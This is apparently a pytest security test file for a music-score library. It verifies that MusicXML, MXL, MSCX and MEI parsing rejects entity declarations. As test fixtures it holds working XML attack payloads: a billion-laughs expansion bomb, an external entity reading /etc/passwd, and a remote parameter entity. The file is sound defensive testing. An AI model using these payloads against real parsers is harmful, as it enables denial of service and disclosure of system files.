"""#192 L3: corpus and MEI XML parsing refuses entity declarations and internal DTD subsets."""

from __future__ import annotations

import time
import xml.etree.ElementTree as ET
import zipfile
from pathlib import Path

import pytest

from musicascript import safexml
from musicascript.corpus.formats import FormatError, parse_score
from musicascript.export.mei import check_mei

# Ten levels of ten: about 10**9 "lol"s if the parser expanded it.
BILLION_LAUGHS = (
    '<?xml version="1.0"?>\n<!DOCTYPE score-partwise [\n  <!ENTITY lol "lol">\n'
    + "".join(
        f'  <!ENTITY lol{i} "{("&lol" + (str(i - 1) if i > 1 else "") + ";") * 10}">\n'
        for i in range(1, 10)
    )
    + "]>\n<score-partwise><work><work-title>&lol9;</work-title></work></score-partwise>\n"
).encode()

EXTERNAL_ENTITY = (
    b'<?xml version="1.0"?>\n'
    b'<!DOCTYPE score-partwise [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>\n'
    b"<score-partwise><work><work-title>&xxe;</work-title></work></score-partwise>\n"
)

PARAMETER_ENTITY = (
    b'<?xml version="1.0"?>\n'
    b'<!DOCTYPE museScore [ <!ENTITY % ext SYSTEM "http://example.invalid/x.dtd"> %ext; ]>\n'
    b'<museScore version="3.02"><Score/></museScore>\n'
)

HOSTILE = {
    "billion_laughs": BILLION_LAUGHS,
    "external_entity": EXTERNAL_ENTITY,
    "parameter_entity": PARAMETER_ENTITY,
}


@pytest.mark.parametrize("name", sorted(HOSTILE))
def test_hostile_documents_are_rejected_quickly(name: str) -> None:
    start = time.perf_counter()
    with pytest.raises(safexml.UnsafeXML):
        safexml.fromstring(HOSTILE[name])
    assert time.perf_counter() - start < 0.5


@pytest.mark.parametrize("name", ["billion_laughs", "external_entity"])
@pytest.mark.parametrize("fmt", ["musicxml", "mxl"])
def test_corpus_reader_rejects_hostile_scores(tmp_path: Path, name: str, fmt: str) -> None:
    path = tmp_path / f"score.{fmt}"
    if fmt == "mxl":
        with zipfile.ZipFile(path, "w", compression=zipfile.ZIP_DEFLATED) as zf:
            zf.writestr("score.musicxml", HOSTILE[name])
    else:
        path.write_bytes(HOSTILE[name])
    start = time.perf_counter()
    with pytest.raises(FormatError, match="not accepted"):
        parse_score(path, fmt)
    assert time.perf_counter() - start < 0.5


def test_mscx_with_internal_subset_is_rejected(tmp_path: Path) -> None:
    path = tmp_path / "x.mscx"
    path.write_bytes(PARAMETER_ENTITY)
    with pytest.raises(FormatError, match="not accepted"):
        parse_score(path, "mscx")


def test_mxl_container_with_entities_is_rejected(tmp_path: Path) -> None:
    path = tmp_path / "c.mxl"
    container = EXTERNAL_ENTITY.replace(b"score-partwise", b"container")
    with zipfile.ZipFile(path, "w") as zf:
        zf.writestr("META-INF/container.xml", container)
        zf.writestr("score.musicxml", b"<score-partwise/>")
    with pytest.raises(FormatError, match="not accepted"):
        parse_score(path, "mxl")


def test_check_mei_reports_hostile_input() -> None:
    start = time.perf_counter()
    problems = check_mei(BILLION_LAUGHS.replace(b"score-partwise", b"mei"))
    assert time.perf_counter() - start < 0.5
    assert problems and "not accepted" in problems[0]
    assert "not accepted" in check_mei(EXTERNAL_ENTITY)[0]


def test_external_doctype_line_is_still_accepted() -> None:
    # Real MusicXML files carry this line; expat does not fetch the DTD.
    root = safexml.fromstring(
        b'<?xml version="1.0"?>\n<!DOCTYPE score-partwise PUBLIC '
        b'"-//Recordare//DTD MusicXML 3.1 Partwise//EN" '
        b'"http://www.musicxml.org/dtds/partwise.dtd">\n<score-partwise version="3.1"/>\n'
    )
    assert root.tag == "score-partwise"


def test_malformed_xml_is_still_a_parse_error() -> None:
    with pytest.raises(ET.ParseError):
        safexml.fromstring(b"<a><b></a>")
    with pytest.raises(ET.ParseError):
        safexml.fromstring(b"<!DOCTYPE")
